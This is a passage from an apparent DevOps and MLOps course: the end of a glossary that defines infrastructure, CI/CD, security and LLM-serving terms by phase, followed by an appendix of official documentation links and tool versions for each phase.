| **Reverse Proxy** | Server-side intermediary handling TLS termination, routing, load balancing, header sanitization, rate limiting, and buffering. | 02 |
| **SAN (Subject Alternative Name)** | X.509 certificate extension specifying valid DNS names and IPs (replaces legacy `CN`). | 02 |
| **SNI (Server Name Indication)** | TLS `ClientHello` field identifying target hostname so one IP:443 can serve multiple certificates. | 02 |
| **SSE (Server-Sent Events)** | Long-lived HTTP response stream (`text/event-stream`) widely used for real-time LLM token streaming; requires `proxy_buffering off`. | 02 |
| **`TIME_WAIT`** | TCP post-close state (`2*MSL`, ~60s on Linux) held by the active closer to prevent stale packet collision; mitigated on proxies via upstream `keepalive`. | 02 |
| **WireGuard** | High-speed, minimal in-kernel Linux VPN protocol using Noise/Curve25519/ChaCha20-Poly1305. | 02 |
| **`actions/checkout@v7`** | Current GitHub Actions checkout action (Node 24) refusing untrusted fork PR checkouts under `pull_request_target`/`workflow_run` by default. | 03 |
| **`blob` / `tree` / `commit` / `tag`** | Git's four immutable content-addressable object types stored inside `.git/objects`. | 03 |
| **Conventional Commits** | Structured commit-message convention (`feat`, `fix`, `feat!`, `BREAKING CHANGE`) driving automated SemVer bumps and changelogs. | 03 |
| **DORA Metrics** | Four software delivery performance metrics: deployment frequency, lead time for changes, change failure rate, and MTTR. | 03 |
| **`--force-with-lease`** | Safe rewritten-history push that aborts if the remote branch changed unexpectedly since last fetch. | 03 |
| **Push Protection** | GitHub secret-scanning guardrail rejecting pushes containing plaintext credentials before they enter Git history. | 03 |
| **`reflog`** | Local log of `HEAD` and branch-ref movements enabling recovery of deleted branches or reset commits for ~30–90 days. | 03 |
| **`reftable`** | Binary Git reference backend (default in upcoming Git 3.0) replacing loose files/packed-refs for speed and case-insensitive OS safety. | 03 |
| **Repository Rulesets** | Modern GitHub branch/tag/push governance mechanism supporting rule layering, `evaluate` dry-run mode, and org-wide enforcement. | 03 |
| **`rerere`** | *Reuse Recorded Resolution* — Git cache remembering prior manual conflict resolutions across rebases. | 03 |
| **SemVer 2.0.0** | `MAJOR.MINOR.PATCH` versioning contract communicating breaking changes, compatible features, and fixes. | 03 |
| **Trunk-Based Development** | Branching strategy integrating tiny short-lived branches continuously into an always-deployable `main` trunk behind feature flags. | 03 |
| **`zdiff3`** | Git conflict marker style showing `ours`, common ancestor `base`, and `theirs` for accurate 3-way resolution. | 03 |
| **3-2-1-1-0 Backup Rule** | 3 copies, 2 media types, 1 off-site, 1 immutable/WORM copy, 0 errors on automated restore tests. | 04 |
| **Atomic Write** | Writing data to a temp file and renaming (`mv`/`os.replace`) on the same filesystem so readers never observe truncated content. | 04 |
| **Dead-Man's Switch** | Heartbeat monitoring alerting when an expected periodic job success ping *fails to arrive* (catches silent cron/timer death). | 04 |
| **Exponential Backoff + Jitter** | Retry delay doubling per attempt plus random spread, preventing thundering-herd retry storms against recovering APIs. | 04 |
| **`flock`** | Advisory file-locking utility preventing overlapping executions of scheduled maintenance/cron scripts. | 04 |
| **Idempotency** | Property where executing an operation 1× or N× yields the identical final state with no duplicate side effects. | 04 |
| **Tar-Slip** | Archive extraction vulnerability where `../` member paths escape the destination directory; mitigated by `filter="data"` + resolved-prefix validation. | 04 |
| **`uv` / `ruff`** | Fast Rust-based Python package/project manager (`uv 0.13.x`) and linter/formatter (`ruff 0.17.8`) from Astral. | 04 |
| **Ansible Vault** | AES-256 encryption mechanism protecting secrets inside Ansible YAML variables/files. | 05 |
| **Dynamic Inventory** | Plugin (e.g., `amazon.aws.aws_ec2`) querying live cloud APIs instead of maintaining stale static host IP lists. | 05 |
| **FQCN (Fully Qualified Collection Name)** | Explicit `<namespace>.<collection>.<module>` identifier (e.g., `ansible.builtin.template`) required for deterministic Ansible playbooks. | 05 |
| **Molecule** | Official Ansible role testing framework validating syntax, convergence, idempotence (`changed=0`), and assertions in disposable environments. | 05 |
| **BOM (Bill of Materials)** | Maven POM imported with `scope=import` aligning compatible versions of related libraries in one place. | 06 |
| **Clean as You Code** | SonarQube methodology enforcing strict quality gates on new/modified code without blocking legacy backlogs. | 06 |
| **JaCoCo (`0.8.16`)** | Java bytecode instrumentation tool producing line/branch test-coverage reports and hard CI ratio gates. | 06 |
| **JUnit `6.1.3`** | Current unified JUnit major generation (Java 17+ baseline) aligning Platform, Jupiter, and Vintage versions. | 06 |
| **SCA (Software Composition Analysis)** | Automated scanning of direct and transitive dependencies for known CVEs and license risks (e.g., Trivy `fs`, OWASP Dependency-Check). | 06 |
| **Testcontainers** | Library launching disposable real Docker services (PostgreSQL, Redis, Kafka) during integration tests (`*IT.java`). | 06 |
| **Artifact Attestation** | Cryptographic SLSA provenance statement (via `actions/attest-build-provenance@v4` / `actions/attest`) proving which repo/commit/workflow built an artifact. | 07 |
| **Composite Action** | Reusable bundle of sequential shell/action steps (`action.yml`) invoked inside a single GitHub Actions job. | 07 |
| **OIDC Federation** | Keyless short-lived cloud auth exchanging a signed GitHub JWT (`id-token: write`) for temporary AWS STS credentials instead of static access keys. | 07 |
| **"Pwn Request"** | Supply-chain exploit where `pull_request_target`/`workflow_run` checks out untrusted fork PR code with elevated secrets/write tokens. | 07 |
| **Reusable Workflow (`workflow_call`)** | Parameterized multi-job GitHub Actions pipeline shared across repositories with explicit inputs, outputs, and secrets. | 07 |
| **SHA Pinning** | Referencing third-party GitHub Actions by immutable 40-char commit SHA rather than mutable `@vX` tags to stop supply-chain hijacks. | 07 |
| **JCasC** | *Jenkins Configuration as Code* — YAML-based declarative management of Jenkins controllers, RBAC, credentials bindings, and libraries. | 08 |
| **Shared Library (Jenkins)** | Versioned external Groovy repo (`vars/*.groovy`) standardizing CI/CD pipeline logic across many microservice repositories. | 08 |
| **BuildKit** | Modern Docker build engine supporting parallel stages, `--mount=type=cache`, `--mount=type=secret`, SBOMs, and provenance. | 09 |
| **KRaft** | Kafka Raft metadata consensus mode replacing Apache ZooKeeper (mandatory in Kafka 4.x). | 09 |
| **Multi-Stage Build** | Dockerfile pattern compiling in a heavy SDK stage and copying only final runtime artifacts into a minimal non-root image. | 09 |
| **Valkey** | Linux Foundation open-source drop-in alternative to Redis. | 09 |
| **AWS Provider v6** | Terraform/OpenTofu AWS provider adding per-resource `region` attributes and `@<regionID>` import suffixes. | 10 |
| **`use_lockfile = true`** | Native S3 `.tflock` state locking in Terraform 1.10+ and OpenTofu, retiring legacy DynamoDB lock tables. | 10 |
| **Confused Deputy (IAM)** | Attack where a service is tricked by another account into misusing a role; mitigated with `aws:SourceAccount`/`aws:SourceArn`. | 11 |
| **IMDSv2** | Session-token-based EC2 Instance Metadata Service preventing SSRF credential theft (`http_tokens = "required"`). | 11 |
| **S3 Gateway Endpoint** | Free VPC route keeping private-subnet S3 traffic inside AWS without NAT Gateway per-GB data fees. | 11 |
| **Gateway API** | Modern Kubernetes traffic-routing standard (`Gateway`, `HTTPRoute`) superseding classic Ingress and retired `kubernetes/ingress-nginx` (EOL Mar 2026). | 12 |
| **Karpenter** | High-speed Kubernetes node autoscaler provisioning right-sized EC2/Spot/Graviton/GPU nodes directly. | 12 |
| **PSS (`restricted`)** | Pod Security Standards strictest profile enforcing non-root, `readOnlyRootFilesystem`, dropped capabilities, and `RuntimeDefault` seccomp. | 12 |
| **Argo CD (`v3.6.7`)** | Declarative pull-based GitOps continuous-delivery controller reconciling Kubernetes clusters continuously to Git state. | 13 |
| **`ApplicationSet`** | Argo CD CRD generating multi-environment/multi-cluster `Application` objects automatically from generators. | 13 |
| **Progressive Delivery** | Canary/Blue-Green traffic shifting with automated metric-driven rollback (e.g., Argo Rollouts + Prometheus). | 13 |
| **Golden Signals** | Google SRE core metrics: Latency, Traffic, Errors, and Saturation. | 14 |
| **OpenTelemetry (OTel)** | Vendor-neutral standard collecting and exporting metrics, logs, and traces via OTLP. | 14 |
| **SLI / SLO / SLA** | Service Level Indicator (measurement), Objective (internal target + error budget), and Agreement (contractual commitment). | 14 |
| **Cosign (`v3.1.7`)** | Sigstore tool for keyless OIDC container/artifact signing and verification bundles. | 15 |
| **Kyverno (`v1.20.0`)** | Kubernetes Policy-as-Code engine using CEL-based `ValidatingPolicy` (replacing legacy `ClusterPolicy`). | 15 |
| **OpenBao (`v2.7.4`)** | Linux Foundation open-source fork of HashiCorp Vault (`v2.2.3`) with PQC ML-DSA/ML-KEM support. | 15 |
| **SBOM** | Software Bill of Materials (SPDX/CycloneDX JSON) inventorying every package and transitive library in an artifact. | 15 |
| **DVC (`v3.67.1`)** | Data Version Control tracking lightweight dataset hashes in Git while storing large blobs in S3/object storage. | 16 |
| **MLflow (`v3.18.2`)** | Experiment tracking, evaluation, LLM tracing, and model registry using `@champion`/`@challenger` aliases. | 16 |
| **Training-Serving Skew** | Accuracy drop caused by inconsistent feature computation between offline training and online serving. | 16 |
| **Data Drift / Concept Drift** | Shift in input distribution `P(X)` (measured via PSI/KS/Evidently) vs. shift in target mapping `P(Y\|X)` (needs labels). | 17 |
| **KServe (`v0.17`)** | CNCF Kubernetes serving standard adding GenAI-first `LLMInferenceService` CRD and KV-cache-aware routing. | 17 |
| **PSI (Population Stability Index)** | Distribution-shift metric (`<0.10` stable, `0.10–0.25` warn, `>=0.25` critical drift/retrain). | 17 |
| **TorchServe (Deprecated)** | PyTorch model server **archived Aug 7, 2025** — superseded by Triton, LitServe, Ray Serve, BentoML, or KServe. | 17 |
| **KV Cache / PagedAttention** | Cached attention key/value tensors stored in paged GPU memory blocks (vLLM) to avoid recomputing prompt history. | 18 |
| **Quantization (`FP8`/`INT4`)** | Lowering weight precision (2B→1B→0.5B per param) to fit larger LLMs in GPU VRAM with higher throughput. | 18 |
| **TPM (Tokens Per Minute)** | Token-aware rate-limiting unit preventing giant prompts from exhausting GPU compute and budgets. | 18 |
| **TTFT / TPOT** | *Time To First Token* (prefill, compute-bound) vs. *Time Per Output Token* (decode, memory-bandwidth-bound). | 18 |
| **vLLM (`v0.35.0`)** | High-throughput open-source LLM serving engine using PagedAttention and continuous batching. | 18 |
| **HITL (Human-in-the-Loop)** | Approval gate pausing high-risk agent tool calls (refunds, deletes, deploys) until a human explicitly approves or rejects. | 19 |
| **Hybrid Search / RRF** | Combining dense vector similarity with BM25 lexical search via *Reciprocal Rank Fusion* (`sum(1/(k + rank))`) without brittle score normalization. | 19 |
| **Indirect Prompt Injection** | Attack hiding malicious instructions inside retrieved documents, emails, or web pages to hijack an agent's tool calls. | 19 |
| **Langfuse (`v4`)** | OpenTelemetry-native LLM/agent observability platform capturing spans, retrieval latency, tool payloads, token cost, and evaluations. | 19 |
| **pgvector (`v1.0.0`) / Qdrant (`v1.20.4`)** | Vector DB options: `pgvector` for transactional Postgres ACL joins (HNSW iterative scans); `Qdrant` for high-scale filtered hybrid BM25+dense search with TurboQuant. | 19 |
| **Temporal (`v1.33.0`)** | Durable execution engine checkpointing multi-step agent workflows so crashes, timeouts, and long HITL pauses resume safely without duplicate side effects. | 19 |
| **Blameless Postmortem** | Structured 48-hour SEV-1/2 review focused on system and guardrail gaps rather than individual blame, producing owned preventive tests/alerts. | 20 |
| **Burn Rate (SLO)** | Rate at which a service consumes its error budget relative to a 30-day window (`14.4×` fast burn pages 24×7; `6×` slow burn opens a ticket). | 20 |
| **FinOps** | Cloud & AI financial engineering discipline balancing reliability, speed, and cost via tagging, S3 Gateway Endpoints, Spot/Graviton, FP8 quantization, and LLM routing/budget caps. | 20 |
| **KEDA** | Kubernetes Event-driven Autoscaler scaling Kafka/RabbitMQ/Temporal workers based on queue depth or consumer lag rather than CPU alone. | 20 |
| **OpenSearch / ELK** | Full-text Lucene-based log search and analytics stack complementing label-indexed **Loki** for compliance/SIEM regex queries. | 20 |
| **RPO / RTO** | *Recovery Point Objective* (max tolerable data loss window) and *Recovery Time Objective* (max tolerable downtime to restore service). | 20 |
| **Warm Standby / Pilot Light** | Multi-region DR patterns balancing recovery speed and cost: warm standby keeps minimal live capacity; pilot light replays/scales from immutable backups on failover. | 20 |

---

<!-- SOURCE: appendices/02_references.md -->

# Appendix B — Official Documentation and References

*(Verified and updated progressively per phase. Last checked: December 24, 2026.)*

## Phase 01 — Linux Administration & OS Fundamentals

- **Ubuntu 26.04 LTS (*Resolute Raccoon*) Release Notes:** https://documentation.ubuntu.com/ (Canonical official release docs — Kernel 7.0, `systemd` 259, OpenSSH 10.2p1, Chrony 4.8 default)
- **Ubuntu 24.04 LTS (*Noble Numbat*) Release Notes:** https://discourse.ubuntu.com/ (Kernel 6.8 GA, `systemd` 255.4, OpenSSH 9.6p1, `ssh.socket` activation)
- **Debian 13 (*Trixie*) Release Notes:** https://www.debian.org/releases/trixie/releasenotes
- **Red Hat Enterprise Linux 10 Documentation:** https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/10
- **Alpine Linux Releases & Wiki:** https://alpinelinux.org/
- **Linux Kernel Documentation (EEVDF, `sched_ext`, cgroups v2, PSI):** https://docs.kernel.org/
- **`systemd` Manual Pages (`systemd.unit`, `systemd.service`, `systemd.exec`, `systemd.timer`, `journalctl`):** https://www.freedesktop.org/software/systemd/man/
- **OpenSSH Release Notes (9.8, 10.0, 10.2, 10.6):** https://www.openssh.com/releasenotes.html
- **GNU Bash Reference Manual (5.3):** https://www.gnu.org/software/bash/manual/
- **ShellCheck (Bash static analyzer):** https://www.shellcheck.net/
- **Filesystem Hierarchy Standard (FHS 3.0):** https://refspecs.linuxfoundation.org/FHS_3.0/fhs/index.html
- **Brendan Gregg — *USE Method* & *Linux Performance*:** https://www.brendangregg.com/usemethod.html
- **Java 25 LTS & Spring Boot 4.x Reference Docs:** https://docs.spring.io/spring-boot/
- **Python 3.14 Documentation & FastAPI Docs:** https://docs.python.org/3/ | https://fastapi.tiangolo.com/

## Phase 02 — Computer Networking & Reverse Proxies

- **NGINX Documentation (`http2`, `http3`, `ngx_http_upstream_module`, `ngx_http_proxy_module`):** https://nginx.org/en/docs/
- **NGINX Downloads & Branch Lifecycle (`1.30.x` stable; `1.28.x` EOL Apr 2026):** https://nginx.org/en/download.html | https://endoflife.date/nginx
- **OpenSSL 3.5 LTS Official Releases:** https://openssl-library.org/source/
- **Spring Boot 4.2 Forwarded Headers (`server.request.header.forwarded`):** https://docs.spring.io/spring-boot/how-to/webserver.html
- **`nftables` Wiki (Linux Netfilter):** https://wiki.nftables.org/
- **WireGuard Documentation:** https://www.wireguard.com/
- **RFC 8446 (TLS 1.3), RFC 9114 (HTTP/3), RFC 9113 (HTTP/2):** https://www.rfc-editor.org/
- **Wireshark & `tcpdump` Documentation:** https://www.wireshark.org/docs/ | https://www.tcpdump.org/manpages/tcpdump.1.html

## Phase 03 — Git, GitHub & Professional Workflows

- **Git Official Documentation (`git-scm.com`, Git 2.98.0 / 3.0 `BreakingChanges`):** https://git-scm.com/docs
- **GitHub Repository Rulesets Documentation:** https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets
- **GitHub Secret Scanning & Push Protection:** https://docs.github.com/en/code-security/secret-scanning
- **`actions/checkout` (v7 security hardening & Node 24):** https://github.com/actions/checkout
- **Conventional Commits 1.0.0:** https://www.conventionalcommits.org/en/v1.0.0/
- **Semantic Versioning 2.0.0:** https://semver.org/
- **DORA Research Program:** https://dora.dev/

## Phase 04 — Bash, Python & Infrastructure Automation

- **Astral `uv` Documentation:** https://docs.astral.sh/uv/
- **Astral `ruff` Documentation:** https://docs.astral.sh/ruff/
- **Python `tomllib`, `tarfile` (`filter="data"`), `subprocess` Docs:** https://docs.python.org/3/library/
- **GNU Bash Reference Manual (Parameter Expansion & Traps):** https://www.gnu.org/software/bash/manual/
- **PyYAML (`safe_load`):** https://pyyaml.org/wiki/PyYAMLDocumentation
- **HTTPX Documentation:** https://www.python-httpx.org/

## Phase 05 — Ansible & Configuration Management

- **Ansible Core & Collection Docs (`ansible-core 2.22`):** https://docs.ansible.com/
- **Amazon AWS Collection (`amazon.aws.aws_ec2`):** https://docs.ansible.com/ansible/latest/collections/amazon/aws/aws_ec2_inventory.html
- **Molecule & `ansible-lint`:** https://ansible.readthedocs.io/projects/molecule/ | https://ansible.readthedocs.io/projects/lint/

## Phase 06 — Build Automation & Application Testing

- **Apache Maven (`3.9.16` / `3.10.3` / `4.0-rc`):** https://maven.apache.org/guides/
- **Gradle (`9.9.4`):** https://docs.gradle.org/current/userguide/userguide.html
- **JUnit (`6.1.3`):** https://junit.org/junit5/docs/current/user-guide/ *(check `junit.org` for JUnit 6 docs)*
- **JaCoCo (`0.8.16`):** https://www.jacoco.org/jacoco/trunk/doc/
- **SonarQube Server (`2026.5 LTA` / `2026.6`):** https://docs.sonarsource.com/
- **Testcontainers:** https://testcontainers.com/

## Phase 07 — GitHub Actions CI/CD Engineering

- **GitHub Actions Documentation:** https://docs.github.com/en/actions
- **Security Hardening for GitHub Actions (OIDC, `pull_request_target`, SHA pinning):** https://docs.github.com/en/actions/security-for-github-actions
- **Core Actions (Dec 2026 majors):** `actions/checkout@v7`, `actions/setup-java@v6`, `actions/setup-python@v7`, `actions/setup-node@v7`, `actions/cache@v6`, `github/codeql-action@v4`, `actions/attest-build-provenance@v4`
- **AWS IAM OIDC Provider Setup:** https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/configuring-openid-connect-in-amazon-web-services

## Phase 08 — Jenkins Enterprise CI/CD

- **Jenkins Official Documentation & LTS `2.580.3` Changelog:** https://www.jenkins.io/doc/ | https://www.jenkins.io/changelog-stable/
- **Jenkins Java Support Policy (OpenJDK 21 / 25):** https://www.jenkins.io/doc/administration/requirements/java/
- **Jenkins Configuration as Code (JCasC):** https://plugins.jenkins.io/configuration-as-code/

## Phase 09 — Docker & Container Engineering

- **Docker Engine / BuildKit / Compose Spec:** https://docs.docker.com/
- **PostgreSQL 18 Official Image (`PGDATA` / `/var/lib/postgresql`):** https://hub.docker.com/_/postgres
- **Apache Kafka 4.2 Official Image (KRaft):** https://hub.docker.com/r/apache/kafka
- **Redis 8 & Valkey:** https://hub.docker.com/_/redis | https://valkey.io/
- **Trivy Container Scanner:** https://trivy.dev/

## Phase 10 — Terraform & Infrastructure as Code

- **Terraform S3 Backend (`use_lockfile`):** https://developer.hashicorp.com/terraform/language/backend/s3
- **Terraform AWS Provider v6 Upgrade Guide:** https://registry.terraform.io/providers/hashicorp/aws/latest/docs/guides/version-6-upgrade
- **OpenTofu Docs:** https://opentofu.org/docs/
- **Checkov IaC Scanner:** https://www.checkov.io/

## Phase 11 — AWS Cloud Engineering

- **AWS Well-Architected & IAM Docs (`validate-policy`, `PassRole`):** https://docs.aws.amazon.com/IAM/latest/UserGuide/
- **AWS VPC, ALB/NLB, RDS Multi-AZ, ECS/EKS, KMS & Secrets Manager:** https://docs.aws.amazon.com/

## Phase 12 — Kubernetes & Amazon EKS

- **Kubernetes `v1.38` Docs:** https://kubernetes.io/docs/
- **Amazon EKS `1.37` Lifecycle & Pod Identity:** https://docs.aws.amazon.com/eks/
- **Helm 4 Docs (Helm 3 security EOL Feb 10, 2027):** https://helm.sh/docs/
- **Kubernetes Gateway API & `ingress-nginx` Retirement Notice:** https://gateway-api.sigs.k8s.io/ | https://kubernetes.io/blog/

## Phase 13 — GitOps & Argo CD

- **Argo CD `v3.6.7` Docs & Releases:** https://argo-cd.readthedocs.io/ | https://github.com/argoproj/argo-cd/releases
- **Argo Rollouts & OpenGitOps Principles:** https://argo-rollouts.readthedocs.io/ | https://opengitops.dev/

## Phase 14 — Observability & SRE

- **Prometheus `v3.17.0` / Grafana `v13.4.1` / Loki `v3.7.11` / OpenTelemetry `v0.167.0`:** https://prometheus.io/docs/ | https://grafana.com/docs/ | https://opentelemetry.io/docs/
- **Google SRE Workbook (SLO Multi-Window Burn Rate):** https://sre.google/workbook/alerting-on-slos/

## Phase 15 — DevSecOps & Supply Chain Security

- **Trivy `v0.77.0` / Cosign `v3.1.7` / Kyverno `v1.20.0`:** https://trivy.dev/ | https://docs.sigstore.dev/ | https://kyverno.io/docs/
- **HashiCorp Vault `v2.2.3` / OpenBao `v2.7.4` / ESO:** https://developer.hashicorp.com/vault/docs | https://openbao.org/docs/ | https://external-secrets.io/

## Phase 16 — MLOps Training & Infrastructure

- **MLflow `v3.18.2` / Airflow `v3.4.1` / PyTorch `v2.16.0` / DVC `v3.67.1` / scikit-learn `v1.10.0`:** https://mlflow.org/docs/latest/ | https://airflow.apache.org/docs/ | https://pytorch.org/docs/ | https://dvc.org/doc | https://scikit-learn.org/

## Phase 17 — ML Model Serving & Drift Monitoring

- **KServe `v0.17` / BentoML / Evidently AI / FastAPI:** https://kserve.github.io/website/ | https://docs.bentoml.com/ | https://docs.evidentlyai.com/ | https://fastapi.tiangolo.com/
- **TorchServe Archive Notice (Aug 7, 2025):** https://github.com/pytorch/serve

## Phase 18 — LLMOps & Generative AI Infrastructure

- **vLLM `v0.35.0` / Ollama `v0.40.25` / LiteLLM `v1.108.35 LTS`:** https://docs.vllm.ai/ | https://ollama.com/ | https://docs.litellm.ai/

## Phase 19 — RAG Systems, AI Agents & AgentOps

- **Qdrant `v1.20.4` / pgvector `v1.0.0`:** https://qdrant.tech/documentation/ | https://github.com/pgvector/pgvector
- **LangGraph `1.3.6` / LangChain `v1.7.0` / Spring AI `2.1.1`:** https://langchain-ai.github.io/langgraph/ | https://docs.spring.io/spring-ai/reference/
- **Temporal `v1.33.0` / Langfuse `v4`:** https://docs.temporal.io/ | https://langfuse.com/docs

## Phase 20 — Enterprise Production Engineering & Final Capstone

- **AWS Well-Architected Framework & Disaster Recovery Guide:** https://docs.aws.amazon.com/wellarchitected/
- **Google SRE Books & Multi-Window Burn-Rate Alerting:** https://sre.google/books/ | https://sre.google/workbook/alerting-on-slos/
- **KEDA (Event-Driven Autoscaling):** https://keda.sh/docs/
- **OpenSearch / Elastic Stack Documentation:** https://opensearch.org/docs/latest/ | https://www.elastic.co/docs
- **FinOps Foundation Framework:** https://www.finops.org/framework/
- **Velero (Kubernetes Backup & Restore):** https://velero.io/docs/
